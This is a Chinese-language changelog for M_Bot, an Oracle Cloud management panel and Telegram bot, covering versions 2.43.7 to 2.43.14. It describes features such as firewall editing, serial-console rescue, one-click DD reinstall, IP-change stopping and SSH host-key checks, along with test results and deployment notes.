- **A1 降配通知改双通道**：批量降配结束汇报走 Telegram + Bark 双通道（原只发 Telegram）。
- **E2.1.Micro 补“永久免费”徽章**：配额页 E2.1.Micro（AMD）标题旁加绿色“永久免费”徽章。
- **防火墙一键放行来源四选一**：来源改为浏览器 IP / 全部 / 本机 / IP 段自定义四选，IP 段自定义时须填来源 CIDR；前后端 + 机器人端同步，真机 5/5 通过。
- **机器人菜单 48/49/50**：新增 48 防火墙一键放行、49 A1 跨账号体检、50 邮件域名。
- **邮件 3 个 bug 修复**：删域名先删 DKIM（OCI 要求先删光该域名下的 DKIM 才能删域名，否则 409；DKIM 异步删除中仍 409 时明说重试）；DKIM 创建中报“还在创建中，请稍后重试”；SMTP 凭据可删。IAM 已补：3 租户 Api_User_Policy 各加 `manage email-family`、`manage object-family`、`inspect users`（3→6 条），邮件与对象存储 404 已解决。
- **升版到 v2.43.14**：VERSION、README.md 与 md/en/README.md 顶部、MBOT_PINNED_TAG 三处（install.sh / scripts/deploy.sh / tgbot/client_ops.py）同步改到 v2.43.14；MBOT_PINNED_COMMIT 仍填 v2.43.13 tag 的真实 commit ff7660b65de382a4a8f6e31e721fc1736ab7dc80（v2.43.14 tag 推送后填入）。历史注释里提 v2.43.13 的地方不动（那是 v2.43.13 的改动记录）。
- **测试**：新增 TFTP 43 项与 console-open 回归 6 项，全量本地 5635 项，约 952 秒，3 失败、0 错误、4 跳过——3 个失败全是已知基线（脱敏 `test_repo_tree_passes` ×2 与 `test_no_real_secrets_in_rendered_html`），0 新增失败；菜单 51（TFTP）落地时 7 项计数/状态断言同步修掉（菜单总数 49→50、菜单状态补 `tftp`、rescue.js 注释里的 `confirm()` 字样改写）。
- **部署到 .160 与真机验证**：本次推 GitHub 主分支、打 tag v2.43.14 并部署到 .160；部署后做 TFTP 真机通路验证（本机拉 netboot.xyz.efi 核对字节、再关掉、确认防火墙 UDP 69 规则收回）。待真机验证：控制台救砖、A1 批量降配、邮件域名向导、防火墙增删规则、TFTP 的 EFI Shell 真机下载与完整半自动救砖联动（需测试实例，另行安排）。

## [2.43.13] - 2026-12-10

本版是修订版（修订号 +1）：对照 R-Bot v11.0.0 公开功能补齐五项 Oracle 功能（串行控制台半自动救砖、云监控规则、A1 跨账号批量审计与降配、邮件域名全套、防火墙 Web 编辑器）。功能名与接口形状参考自 R-Bot v11 公开的路由与界面文案，代码全部自写（M_Bot 是 Python，R-Bot v11 是 Rust，无代码可抄、也未抄）。本次推 GitHub 主分支、打 tag v2.43.13 并部署到 .160。

- **串行控制台 Web 终端 + 半自动救砖**：救机页新增“半自动救砖（串行控制台）”卡片（`oci/console_rescue.py` 步骤机 + `web/routes/console_rescue.py`，复用已有终端 websocket 与 `oci/console.py` 控制台连接）。流程 8 步：前置检查 → 建控制台连接 → 重启（确认门控）→ 拦 UEFI → 进 EFI Shell（手动辅助）→ 配网 → 下 netboot → 进单用户（确认门控 + 手动辅助）。每步状态实时可见、可随时停止（停止后不再跑下一步）；重启与改启动参数两步必须用户明确确认后才执行，拒绝确认直接停住不重启。原手动 Netboot 指南保留在同一页作兜底。
- **云监控规则落到实处**：`GET /api/monitor/rules` 不再是空列表 stub，改为真实规则（`tgbot/monitoring.py` 的 `monitor_rules.json` 持久化存储，0600 + 原子写盘）+ 流量守护投影 + 停机保活投影，支持增删改与开关；新增 `/monitor` 页面与开关。规则三类：流量守护自动关机、停机保活自动开机、停机通知。自动关机默认关闭，开启必须勾选容量风险确认（`acknowledged_capacity_risk`），否则 400；页面横幅、开启确认框与触发通知都写明：停 A1 实例可能被 Oracle 回收容量，重开要重新抢机，触发即优雅关机、不二次确认、绝不终止实例。原有 notify/block/limit（断网/限速、不断实例）不变；规则引擎复用已有 10 分钟 `check_instances_job`，不另起调度器。
- **A1 跨账号批量审计 + 批量降配**：`oci/a1_audit.py` + `GET /api/quota/a1-audit`（多 profile 逐个审计：配额/已用/超配数/实例清单，单个账号失败不中断汇总）与 `POST /api/quota/a1-batch-downscale`（目标总量按实例均分，只降配、绝不删除/终止实例；运行中实例降配会重启，接口与页面都明示；容量不足后台重试最多 5 次、每次 30 秒；进度走任务系统，结果报到 Telegram）。降配须 `confirm=true` 否则拒绝；配额页新增“A1 跨账号体检”卡片与批量降配确认框。审计目前只覆盖各账号 home 区域。
- **邮件域名全套**：`oci/email.py` + `web/routes/email.py` 在原有发件人/SMTP 之上加域名管理（增删查）、DKIM（状态/新建/修复——OCI 无原地重生成，修复为删旧建新，selector 为 `mbot-<hex>`）、DKIM/SPF/DMARC 的 DNS 记录展示、测试发送（SMTP 密码只在内存里，不存不记不回显）。新建搭建向导（建域名 → 配 DKIM → DNS → 验证 → 测试发送 → 完成）：有 Cloudflare 凭据时一键建 DKIM CNAME + SPF 记录（复用 `web/routes/dns.py` 的取客户端与最长后缀匹配），无凭据时改显示记录走手动；验证要求域名与 DKIM 同时 ACTIVE 否则停住可重试。原有发件人/SMTP 接口行为不变。
- **防火墙 Web 编辑器**：`oci/firewall.py` + `web/routes/firewall.py` + `/firewall` 页面。查实例主 VNIC → 子网，列出安全列表/NSG 与入站规则；增删规则（TCP/UDP/ICMP/all，端口/范围、来源 CIDR、描述、无状态）与一键放行（默认放行当前浏览器 IP 的 /32，单端口）。每次写操作都是两步：未带 `confirmed=true` 只返回预览（含规则摘要与共用组警告）且零写 OCI，确认后才写。页面横幅与每个确认框都写明：规则改动会影响共用该安全列表/NSG 的所有资源。无启动时自动开端口、无后台自动开端口，只读调用绝不写。
- **升版到 v2.43.13**：VERSION、README.md 与 md/en/README.md 顶部、MBOT_PINNED_TAG 三处（install.sh / scripts/deploy.sh / tgbot/client_ops.py）同步改到 v2.43.13；MBOT_PINNED_COMMIT 仍填 v2.43.11 tag 的真实 commit 3786de280e7b3e890bb23d50194140f93a08c818（v2.43.13 tag 推送后填入）。历史注释里提 v2.43.12 的地方不动（那是 v2.43.12 的改动记录）。
- **测试**：新增 5 个测试文件共 195 项全过（控制台 21、监控规则 41、A1 审计 26、邮件域名 46、防火墙 61），JS 过 `node --check`。全量本地 5515 项，约 704 秒，3 失败、0 错误、3 跳过——3 个失败全是 v2.43.10 已知基线（脱敏 `test_repo_tree_passes` ×2 与 `test_no_real_secrets_in_rendered_html`），0 新增失败。
- **部署到 .160 与真机验证**：本次推 GitHub 主分支、打 tag v2.43.13 并部署到 .160；部署后仍需真机验证：控制台救砖在真实实例上跑一遍（EFI 菜单标记与 ping 输出格式以实机为准）、A1 超配账号跑一次批量降配、邮件域名走一遍向导（含 CF 一键 DNS）、防火墙在测试子网做一次增删规则。另注意：v2.43.11 的主机密钥建机钉死登记仍未接进建机流程（另案待定，本版未动）。

## [2.43.12] - 2026-12-10

本版是修订版（修订号 +1）：SFTP 救机启动文件改下到用户指定的待救实例，不再经过任何中转机。本次推 GitHub 主分支、打 tag v2.43.12 并部署到 .160。

- **目标机改成待救实例**：v2.37.0 把启动文件备到一台固定中转机（.121）再让用户从那里下，公开版里所有人都会用同一台私人哨兵机——错误的选择。本版改后目标机永远是用户在面板 / 机器人里选的那台待救实例：`oci/sftp_rescue.py` 删 `SFTP_HOST` / `SFTP_PORT` / `MBOT_SFTP_HOST` / `MBOT_SFTP_PORT`，`start_sftp_rescue` 强制要求 `instance_id`，公网 IP 走 OCI 查主 VNIC（`oci/network.get_public_ip`），SSH 端口先试实例记录里存的端口（`tgbot/instance_credentials.get_ssh_port`），再试默认端口与 22（与面板一键直连同款顺序，`TARGET_SSH_PORTS = (16789, 22)`），逐个试连直到连上；文件从 GitHub Release 下到该实例自己的 `/root/sftp-rescue`，SHA256 复核，已存在且一致时跳过重传；返回的 SFTP 地址就是该实例自己的地址。系统层防火墙（UFW/firewalld/iptables/nftables）与 OCI 层防火墙（子网安全列表/NSG）都改查该实例，缺规则只开连上的那个 SSH 端口。`ensure_files_on_121` 改名 `ensure_files_on_target`，`_find_sftp_host_instance` 删除；`default_ssh_key_file()`（守护密钥）不再是默认，目标机 SSH 走默认密钥查找。
- **面板与机器人同步**：`POST /api/rescue/sftp-start` 的 `instance_id` 改必填（缺了直接 400），前端没选实例不发请求；机器人 `rs:sftp` 先弹实例选择器（`rs:sftpi:<idx>`），再对选中的实例跑同一份核心逻辑。`rescue.sftp_*` 文案不变，地址栏现在显示目标机自己的 SFTP 地址。
- **测试 fixture 不再依赖中转机**：`tests/test_v237_sftp_rescue.py` 的真实文件缓存缺失时从 GitHub Release 现下并校验后缓存（`_ensure_real_files`），无网时相关测试跳过，不再要求 `~/workspace/rescue-test-20261206` 事先备好；新增目标机解析测试（记录端口在最前、默认顺序、去重）与 `instance_id` 必填、无公网 IP 报错测试；`tests/test_v239_ssh_port.py` 的 `MBOT_SFTP_PORT` 环境变量测试改为断言该变量已失效（`SFTP_HOST` / `SFTP_PORT` 不再存在）。
- **升版到 v2.43.12**：VERSION、README.md 与 md/en/README.md 顶部、MBOT_PINNED_TAG 三处（install.sh / scripts/deploy.sh / tgbot/client_ops.py）同步改到 v2.43.12；MBOT_PINNED_COMMIT 仍填 v2.43.11 tag 的真实 commit 3786de280e7b3e890bb23d50194140f93a08c818（v2.43.12 tag 推送后填入）。
- **测试**：定向 `tests.test_v237_sftp_rescue` 32 项、`tests.test_v239_ssh_port` 30 项、`tests.test_v2371_panel_fixes`、`tests.test_web_ssh`、`tests.test_tgbot_handlers` + `tests.test_tgbot_handlers_extra`、`tests.test_client_ops`、`tests.test_install_script`、`tests.test_v200_web`、`tests.test_phase5e_deploy` 合计 623 项全过；JS 过 `node --check`（rescue.js）。全量本地 5320 项，约 670 秒，4 失败、0 错误、3 跳过——4 个失败里 1 个是环境问题（新 VM 上 `/var/lib/apt/lists/lock` 不存在，补上后复测通过），其余 3 个是 v2.43.10 已知基线（脱敏 `test_repo_tree_passes` ×2 与 `test_no_real_secrets_in_rendered_html`，命中全是旧文件，0 新增）；v2.43.11 的 6 个 `test_v237_sftp_rescue` 错误已消失，真实文件 fixture 缺失时自动从 GitHub 现下缓存，不再报错。
- **部署到 .160 与真机验证**：本次推 GitHub 主分支、打 tag v2.43.12 并部署到 .160；部署后仍需真机验证：在面板选一台待救实例点“一键启动 SFTP 下载启动文件”，文件应落到该实例自己的 /root/sftp-rescue，显示的 SFTP 地址是该实例的 IP 与端口，.121 不再出现在流程里。

## [2.43.11] - 2026-12-10

本版是修订版（修订号 +1）：主机密钥首次连接自动比对 + 不一致弹框讲具体原因 + 面板/TG 阻塞确认。本次推 GitHub 主分支、打 tag v2.43.11 并部署到 .160。

- **首次连接自动比对**：`web/ssh.py` 新增预期指纹表 `expected_host_keys.json`（0600，flock + 原子写盘，与 `pending_host_keys.json` 同目录）：`record_expected_host_key / get_expected_host_key / clear_expected_host_key`；`POST /api/ssh/known-hosts/expected` 登记、`GET /api/ssh/known-hosts/expected` 列出。`ConfirmingHostKeyPolicy` 首次连接时自动比对：指纹与预期一致直接连、不弹框（写进 known_hosts）；预期存在但不一致直接阻断，按变更处理；没有预期指纹走原来的首次确认流程。已存密钥变了（`BadHostKeyException`）但与预期一致时，自动替换 known_hosts 并重连一次。
- **不一致弹框讲具体原因**：`classify_host_key_mismatch()` 返回三条具体原因（重装/DD/换系统致密钥重生成、公网 IP 被回收重分连到另一台机、中间人拦截冒充），`HostKeyChangedError` 带 `mismatch_reasons`，409 响应原样带 `mismatch_reasons` + `expected_fingerprint`。前端与 TG 弹框原样列出三条，并警告“没重装、没换机就不要确认”。
- **面板阻塞确认**：`web/static/js/app.js` 的 `confirmDialog` 新增 `blocking` 参数：阻塞式只留一个“确认并连接”按钮，没有取消、没有 ×、点遮罩没用、Esc 没用；不点确认，下一步操作走不了。`confirmHostKey` 改走阻塞式，并展示 `mismatch_reasons`；`i18n.js` 新增 `app.host_key_mismatch_reasons_title` / `app.host_key_mismatch_warning`（中英）。
- **TG 单按钮确认**：`tgbot/handlers_client.py` 新增 `HostKeyPendingError`（带指纹、原指纹、变更标志、具体原因）、`host_key_pending_text()`、`host_key_confirm_keyboard()`（只有一颗“✅ 确认并连接”按钮）、`hostkey_callback`（`hk:confirm`，指纹取自 `context.user_data` 的 `hk_pending`，再由 `confirm_host_key` 去 `pending_host_keys.json` 核对，callback_data 里不放指纹）；`_connect_host` 的未知/变更密钥改抛 `HostKeyPendingError`；`_handle_command_text` 收到它记 `hk_pending`、发单按钮消息，后续命令一律拦截重发确认消息，直到点确认（`confirm_host_key` 入库）才放行；`tgbot/bot.py` 注册 `^hk:` 回调。
- **升版到 v2.43.11**：VERSION、README.md 与 md/en/README.md 顶部、MBOT_PINNED_TAG 三处（install.sh / scripts/deploy.sh / tgbot/client_ops.py）同步改到 v2.43.11；MBOT_PINNED_COMMIT 填 v2.43.10 tag 的真实 commit dcc50a82a7927b109ad45289b294e1be74c4dbde（v2.43.11 tag 推送后填入）。
- **测试**：新增 `tests/test_host_key_auto.py` 8 项全过（指纹归一化/比对、原因三条、预期指纹登记/取/清、policy 一致自动放行、不一致阻断带原因、无预期仍抛未知、409 带原因、TG 文案含原因且确认键盘只有一颗按钮）；定向 `tests.test_web_ssh` 102 项、`tests.test_tgbot_handlers` + `tests.test_tgbot_handlers_extra` 239 项全过；JS 过 `node --check`（app.js、i18n.js）。全量本地 5315 项，3 失败、6 错误、3 跳过——3 个失败全是 v2.43.10 已知基线（脱敏 test_repo_tree_passes ×2，命中与基线一致；test_no_real_secrets_in_rendered_html），0 新增失败；6 个错误全是 `test_v237_sftp_rescue`，缺 `~/workspace/rescue-test-20261206` 真实启动文件 fixture，本机没有，无法伪造。本次还把 `install.sh` / `scripts/deploy.sh` 在 git 里改成可执行（100755），之前新 clone 出来是 644，两个可执行位测试会失败。
- **部署到 .160 与真机验证**：本次推 GitHub 主分支、打 tag v2.43.11 并部署到 .160；部署后仍需真机验证：M_Bot 建机后首次 SSH 不弹框直接连、指纹不一致时面板弹框列三条原因且只留一个确认、TG 里不点确认后续命令不执行、点确认后命令恢复。

## [2.43.10] - 2026-12-09

本版是修订版（修订号 +1）：一键 DD 双端简化（网页端去重新认证、机器人端一次点按启动）。本次推 GitHub 主分支、打 tag v2.43.10 并部署到 .160。

- **一键 DD 双端简化**：用户在 iPhone 上实测 v2.43.9 反馈一键 DD 确认太繁琐：网页要点“确认 DD”后又弹“重新认证”再输一遍登录密码；机器人要回复完整实例名再二次确认。本版只留最少的一道确认：网页端 `POST /api/instances/{id}/dd` 去掉 `require_recent_auth`，前端 DD 表单提交去掉 `MBot.withReauth` 包裹，实例名校验通过后直接调接口——只留“完整输入实例名确认”；机器人端 `handle_dd_prompt` 不再等打字输入，点详情“一键DD”直接发确认消息挂“确认 DD”按钮，点一下就启动，`dd.mismatch`、`dd.final_confirm` 两个 i18n 键已删（全树 0 残留），text_input 里 `kind == "dd"` 分支整个删掉。凭据库无密码时仍先问当前 root 密码（DD 触发与新系统共用同一份密码，功能必需，不是确认步骤）。其余一处没动：换 IP、批量终止、单台终止的重新认证仍在；实例名不符仍 400、受保护实例仍 403、已有进行中 DD/换 IP 任务仍 409、P0-16、超时、默认值、双通道通知全不动。
- **升版到 v2.43.10**：VERSION、README.md 与 md/en/README.md 顶部、MBOT_PINNED_TAG 三处（install.sh / scripts/deploy.sh / tgbot/client_ops.py）同步改到 v2.43.10；MBOT_PINNED_COMMIT 仍填 v2.43.9 tag 的 commit（v2.43.10 tag 推送后填入）；版本断言同步改对。
- **测试**：定向 `tests.test_instance_dd` + `tests.test_change_ip_reauth_v2437` 55 项全过（新增 `test_dd_no_reauth_needed`：只登录、不重新认证，DD 必须 200 建任务；机器人新流程断言确认消息含实例名/警告/默认值、挂 `c:dd:0` 按钮、不设 pending_input）；全量 5307 项，3 失败、0 错误、3 跳过——3 个失败全是已知基线（脱敏 test_repo_tree_passes ×2，命中 1222 处与基线一致；test_no_real_secrets_in_rendered_html），0 新增失败；JS 过 `node --check`，Python 过 `compileall`。脱敏：1222 处 = 基线，0 新增。
- **部署到 .160 与真机验证**：本次推 GitHub 主分支、打 tag v2.43.10 并部署到 .160；部署后仍需真机验证 iPhone 上网页点确认 DD 不再弹重新认证、机器人点一下就启动。

## [2.43.9] - 2026-12-09

本版是修订版（修订号 +1）：换 IP 弹框 CSS 修复（手机上确认按钮够得着）+ 撞中目标段时双通道通知（TG + Bark）+ 一键 DD（取代“重置镜像”，原地重装为 Debian 13）+ “重置镜像”删除。本次推 GitHub 主分支、打 tag v2.43.9 并部署到 .160。

- **换 IP 弹框 CSS 修复（手机上确认按钮够得着）**：iPhone 上换 IP 弹框内容太高，底部红色“确认换 IP”按钮被视口底边切掉、够不着。本版只改 `web/static/css/base.css` 的 `.modal-box` 一处（共享方案，所有弹框受益）：`max-height: 88vh; max-height: 88dvh;`（dvh 为主、vh 兜底，修 iOS 上 vh 含浏览器 chrome 的问题）+ `display: flex; flex-direction: column;` + `overflow: hidden`（滚动移到 body 内）；`.modal-body` 加 `overflow-y: auto; min-height: 0; flex: 1 1 auto;`（内容区内部滚动）；`.modal-head`、`.modal-foot` 加 `flex-shrink: 0;`（标题与按钮常驻，确认按钮永远够得着）。另加一条嵌套容器通用规则，覆盖多步骤 div 与 `<form>` 直接子元素（含 `:not([hidden])`，不让隐藏步骤显形；排除嵌套的固定定位子弹框）。移动端 media query 只设 max-width，无需改；`terminal.html` 的 `.term-modal-box` 是独立 class，不受影响。验证：headless Chrome 真实 `themes.css` + `base.css` + 真实换 IP 弹框 markup，390×844 正常态确认按钮完全在视口内；390×600 超高内容（模拟 iOS 地址栏占用）框高 528（= 88dvh），body 内部可滚、头尾钉住、确认按钮全露。
- **撞中目标段时双通道通知（TG + Bark）**：换 IP 撞中目标网段（换到了想要的 IP）时，TG 与 Bark 各发一条，不论网页端还是机器人端发起。网页发起：`web/routes/instances.py` 的 `change_ip` 完成分支，`matched and prefix` 时调新增 `_notify_changeip_prefix_hit()` → `tgbot/notify.py` 的 `notify_dual`（TG + Bark 一次发完）；内容含实例名、旧 IP → 新 IP、尝试次数、目标段；语言按 `get_user_lang(chat_id)`；chat_id/token 缺失静默跳过，发送失败绝不影响接口返回。机器人发起：`tgbot/handlers_extra.py` 的 done 分支，TG 已由进度消息原地编辑覆盖，只补 Bark（走后台线程不阻塞事件循环，失败静默）。未撞中、单换、失败、停止不发。一次换 IP 只走网页或机器人其中一路，每路各调一次，同一 hit 的 TG 与 Bark 各只发一次，无重复。`tgbot/i18n.py` 新增 `changeip.notify_prefix_hit_title` / `_body`（中英双语，TG 与 Bark 共用同一标题/正文）。网页 toast 是界面反馈，不算在双通道里，保留不动；`instances.js` 与 `TaskRegistry` 未改。
- **一键 DD（取代“重置镜像”）**：实例管理里新增一键 DD，原地重装为 Debian 13。网页：卡片“一键DD”按钮在原来“重置镜像”的位置（修复 → 一键DD → IP 管理，仅当 `#dd-modal` 存在才渲染，DD 禁用时隐藏）；弹框默认值 Debian 13、密码登录保持开启、IPv6 关、加 guard 公钥、装安全加固、密码可选、完整实例名确认，`withReauth` 包裹调 `POST /api/instances/{id}/dd`，建 `dd` 任务，进度进任务页，DD 完成与失败走 TG+Bark 双通道通知。机器人：详情“一键DD”→ 回复完整实例名 → 二次确认 →（凭据库无密码时补问当前 root 密码）→ 启动，回复含 task_id。后端：`POST /api/instances/{id}/dd`（`require_recent_auth`）；触发端口取自凭据库（无记录时 22），DD 后新系统用同一端口（无记录时默认 16789）；受保护实例 403、已有进行中 DD/换 IP 任务 409；P0-16（密码登录保持开启）、超时保持现有 30 分钟等待上限（ARM 10 分钟 / AMD 20 分钟只是预计时长提示）。
- **受保护实例不再硬编码真实 IP**：`oci/dd_init.py` 的 `PROTECTED_DD_PUBLIC_IPS` 改为启动时从服务端专属环境变量 `MBOT_PROTECTED_DD_IPS`（逗号分隔）加载；`is_protected_dd_target` 逻辑不变；未配置时启动打 warning 日志明示保护未启用。部署前置：.160 的 `/opt/rbot-clone/.rbot-clone.env` 里加一行 `MBOT_PROTECTED_DD_IPS=203.0.113.1,203.0.113.2`（占位符，实际填 .160 与 .121 的公网 IP），然后重启 web 与 bot；没配这行，DD 保护为空。
- **“重置镜像”（OCI 原生 reinstall）已删除**：网页删卡片按钮、`reinstallTarget` 变量、点击分支、重装表单提交处理与 `#reinstall-modal` 整个弹窗，`web/static/js/i18n.js` 删 10 个 `instances.reinstall*` / `instances.confirm_reinstall` 键，补 `instances.dd_hint`、`instances.terminate_hint`、`instances.terminate_name_mismatch`；机器人删“💿 重装系统”按钮与 `i:reinstall` 回调、`handle_reinstall_prompt`、text_input 的 `reinstall` 分支、`handle_confirm("reinstall")` 分支、dispatch 表项与 import，`tgbot/i18n.py` 删 `instances.action_reinstall` 与 6 个 `reinstall.*` 键；后端删 `POST /api/instances/{id}/reinstall` 路由与 `ReinstallBody`、`reinstall_instance` import，`oci/instance.py` 删 `reinstall_instance` 函数本体（已核实除待删路由与机器人确认流程外，没有任何流程调用它）；README 功能列表“重装系统”改为“一键 DD（原地重装为 Debian 13）”。
- **升版到 v2.43.9**：VERSION、README.md 与 md/en/README.md 顶部、MBOT_PINNED_TAG 三处（install.sh / scripts/deploy.sh / tgbot/client_ops.py）同步改到 v2.43.9；MBOT_PINNED_COMMIT 仍填 v2.43.8 tag 的 commit（v2.43.9 tag 推送后填入）；版本断言同步改对。
- **测试**：新增 `tests/test_instance_dd.py` 44 项全过（保护识别、后端入口默认值/保护拒绝/409/无密码与非法密码 400/DD 禁用/dd_done 与 init_done/触发失败、路由 200/400/403/409、`/reinstall` 404、实例页含 `#dd-modal` 且无重装弹窗、触发端口默认 22 与指定端口、机器人 prompt/名不符/二次确认/启动/补密码/保护/409/键盘、前端静态标记与重装清零断言）；双通道通知定向 `TestChangeIpApi` + `TestChangeipConfirm` 22 项全过；受重装删除影响的既有模块 130 项全过；`tests.test_dd_init` 184 项全过；`tests.test_v237_sftp_rescue` 26 项全过。全量 5307 项，3 失败、0 错误、3 跳过——3 个失败全是已知基线（脱敏 test_repo_tree_passes ×2，命中 1222 处与基线一致；test_no_real_secrets_in_rendered_html），0 新增失败；JS 过 `node --check`，Python 过 `compileall`。脱敏：1222 处 = 基线，0 新增。
- **部署到 .160 与真机验证**：本次推 GitHub 主分支、打 tag v2.43.9 并部署到 .160；部署后仍需真机验证 iPhone 上换 IP 弹框确认按钮、一键 DD 端到端流程、撞中目标段时 TG 与 Bark 是否各收到一条。

## [2.43.8] - 2026-12-09

本版是修订版（修订号 +1）：换 IP 停止能力（网页与机器人双端可停、停下保留当前 IP）+ MBOT_PINNED_COMMIT 与 9 张 PNG 随本次推送上主分支 + 升版。本次只推 GitHub 主分支并打 tag v2.43.8，不部署到 .160（部署待用户定）。

- **换 IP 停止能力（网页与机器人双端）**：以前网页换 IP 同步执行，弹框无进度、无停止按钮；`change_public_ip()` 重试循环不检查停止标志；任务页取消只改记录状态，属于假取消；机器人换 IP 同步执行、不建任务记录、不能停。本版补齐两端：后端 `oci/network.py` 的 `change_public_ip()` 新增 `stop_event` 参数，每轮开头检查停止信号，停下时返回当前绑定 IP（不回滚、不中断本轮 OCI 写操作），响应带 `stopped: True, cancelled: True`，正常返回补 `stopped: False, cancelled: False`；`web/routes/instances.py` 同一实例并发换 IP 返回 409，建任务后取 `TASKS.stop_event(task_id)` 传入并起 `task_store.start_cancel_watcher`（跨进程取消监听，与抢机同一机制），停止时任务置 `cancelled`、接口返回 HTTP 200 带 `stopped`/`cancelled`，三个异常分支已 `cancelled` 的不覆盖成 `failed`。机器人端 `tgbot/handlers_extra.py` 注册与网页同格式 `change-ip` 任务、取 `stop_event`、起 watcher、透传；换 IP 开始后发进行中消息挂「⛔ 停止更换」按钮（复用 `t:cancel:<task_id>`）；停止/完成都原地编辑该消息（编辑失败回退发新消息）；`task_cancel_callback` 有进行中消息时不另发“已取消”，换 IP 任务已结束时回 `changeip.not_running`。`tgbot/i18n.py` 新增 `changeip.in_progress` / `in_progress_single` / `stop` / `stopped` / `not_running`（中英双语）。
- **换 IP 停止前端**：`web/static/js/i18n.js` 新增 7 键（含 `change_ip_close_note`“关掉弹框不会停止换 IP，可在实例卡片或任务页停止。”）；`web/templates/instances.html` 弹框加状态行（真转圈 `.spinner`，`web/static/css/base.css` 新增 `@keyframes spin`，替代静态 ⏳）+ 关闭说明小字 + 停止按钮；`web/static/js/instances.js`：卡片运行徽章 + 停止按钮、1.5 秒轮询、只在任务真正变 `cancelled` 后 toast「已停止更换」（调完取消接口不提前报）、定位窗口期内停止按钮提示“正在定位任务”、确认处理按 v2.43.7 的 `MBot.withReauth(...)` 包裹版重写。停止只在重试轮次之间生效，不中断单轮解绑/绑定；停下后保留当前 IP、不回滚；任务标 `cancelled` 而非失败；日志与返回写明当前 IP 和尝试次数；重复停止安全返回无正在进行的换 IP；网页与机器人可互停。
- **MBOT_PINNED_COMMIT 随本次推送上主分支**：v2.43.7 tag 推送后用 `git ls-remote` 查得真实 commit e420ed83760b4181394fb8d82e707a64e512955f 填入 staging 三处（install.sh / scripts/deploy.sh / tgbot/client_ops.py），本次随 v2.43.8 一起推上主分支。
- **9 张 PNG 随本次推送上主分支**：`web/static/favicon.png` + `docs/screenshots/` 下 8 张截图（instances / overview / tasks / terminal 各中英），主分支上 README 引用的截图是旧版/缺失，本次一起补齐。
- **升版到 v2.43.8**：VERSION、README.md 与 md/en/README.md 顶部、MBOT_PINNED_TAG 三处（install.sh / scripts/deploy.sh / tgbot/client_ops.py）同步改到 v2.43.8；MBOT_PINNED_COMMIT 仍填 v2.43.7 tag 的 commit（v2.43.8 tag 推送后填入）；版本断言同步改对。
- **测试**：新增 9 项（`tests/test_change_ip_prefix.py` 2 项：已置位停止时零 OCI 写调用、当前 IP 保持旧 IP；第二轮开头停止时保留已换上的新 IP、不回滚；`tests/test_web_instance_ops.py` 3 项：停止保持当前 IP + 任务 `cancelled`、并发 409、已取消任务不被标 `failed`；`tests/test_bot_change_ip_prefix.py` 4 项：停止结果标 `cancelled` + 原地编辑、取消回调 3 项）。定向四组（test_network、test_change_ip_prefix、test_web_instance_ops、test_bot_change_ip_prefix）161 项全过；全量 5273 项，3 失败、0 错误——3 个失败全是已知基线（脱敏 test_repo_tree_passes ×2，命中 1222 处与基线一致；test_no_real_secrets_in_rendered_html），0 新增失败；JS 过 `node --check`，Python 过 `compileall`。脱敏：1222 处 = 基线，0 新增。修好过程中的两处：① 全量第一次跑完 5 失败，除 3 基线外机器人 `test_confirm_changeip` 与 `test_handle_confirm_deletes_confirmation_message` 断言结果在 `_reply` 文本里——改后结果走原地编辑，已修（`make_context` 加 `context.bot.edit_message_text = AsyncMock()`，两测试改断言编辑调用）；② 第二次全量 5 失败，两项 DD 测试抖动，根因是任务先标 `done`、再在 `_notify_grab_success` 里起 DD，而 DD 前的防火墙同步含一次真实 OCI 查询（约 2 秒，随网络波动），超出测试原 2 秒轮询窗口，两测试改用 10 秒轮询“已起 DD 初始化任务”的写法（只改测试，未动产品代码），第三次全量回到 3 基线。
- **未部署、未真机验证**：本次只推 GitHub，不部署到 .160；部署后仍需真机验证网页弹框/卡片/任务页停止、机器人停止按钮、撞段中途停止、网页发起机器人停止与机器人发起网页停止的双端互通、重复停止安全性。

## [2.43.7] - 2026-12-09

本版是修订版（修订号 +1）：换 IP 免重新认证（用户定）+ 重新认证弹框补齐 + “最多换几次”上限 50→200。只改 staging 树，不推 GitHub。

- **换 IP 免重新认证（2026-12-09 用户定）**：换 IP 只是断网换地址、可再换回来，不像删机删盘不可逆；用户是面板唯一管理员，要顺手。`web/routes/instances.py` 的 `change_ip` 路由去掉 `require_recent_auth` 依赖，只留登录校验；路由 docstring 与模块头同步注明免掉的原因。批量终止、重装、单台终止三处仍要求 10 分钟内重新认证过，不动。
- **重新认证弹框补齐（给批量终止 / 重装 / 单台终止用）**：后端注释说的“403 + code=reauth_required”以前并不真实存在——`require_recent_auth` 只抛普通 403，前端也完全没有 reauth 代码。本版补齐两端：`web/deps.py` 新增 `ReauthRequiredError(HTTPException)` 子类（code=`reauth_required`，detail 沿用原句），`require_recent_auth` 改抛它；`web/app.py` 的 HTTPException handler 在异常带 code 属性时把 code 一并返给前端（其他异常响应形状不变）。前端 `web/static/js/app.js` 新增共享弹框 `promptPassword`（密码输入框，自动聚焦、回车确认、Esc/点遮罩/取消返回 null，密码只放内存传接口）、`reauthenticate()`（弹密码框调 POST /api/auth/reauth，带 noRedirect:true——密码错返 401，不带会跳登录页；成功 true，取消/密码错/锁定返回 false 且后端 error 原文 toast 出来）与 `withReauth(fn)`（跑 fn，捕获 403 + code=reauth_required——或 403 且 error 文本含“重新认证”时也认，防后端旧版——就认证后重试一次；其他错误、取消/认证失败抛原错），三者挂到 MBot 导出表。`web/static/js/instances.js` 里换 IP 确认、批量操作（批量终止走这里）、单台终止、重装四处提交入口用 withReauth 包一层（只包这几个敏感入口，不动其他调用）。`web/static/js/i18n.js` 在 app.host_key_* 键附近补 6 个中英双语键（app.reauth_title / reauth_hint / reauth_password_ph / reauth_confirm / reauth_failed / reauth_empty）。
- **“最多换几次”上限 50→200（默认值 10 不变）**：五处同步——`web/routes/instances.py` ChangeIpBody `le=50`→200；`oci/network.py` 校验 `<= 50`→`<= 200`，docstring 与报错文案“1–50”→“1–200”；`web/static/js/instances.js` 前端校验 `> 50`→`> 200`；`web/static/js/i18n.js` 文案“1–50”→“1–200”（中英）；`web/templates/instances.html` max="50"→max="200"。既有测试里 51 为越界值的三处断言同步改成 201。
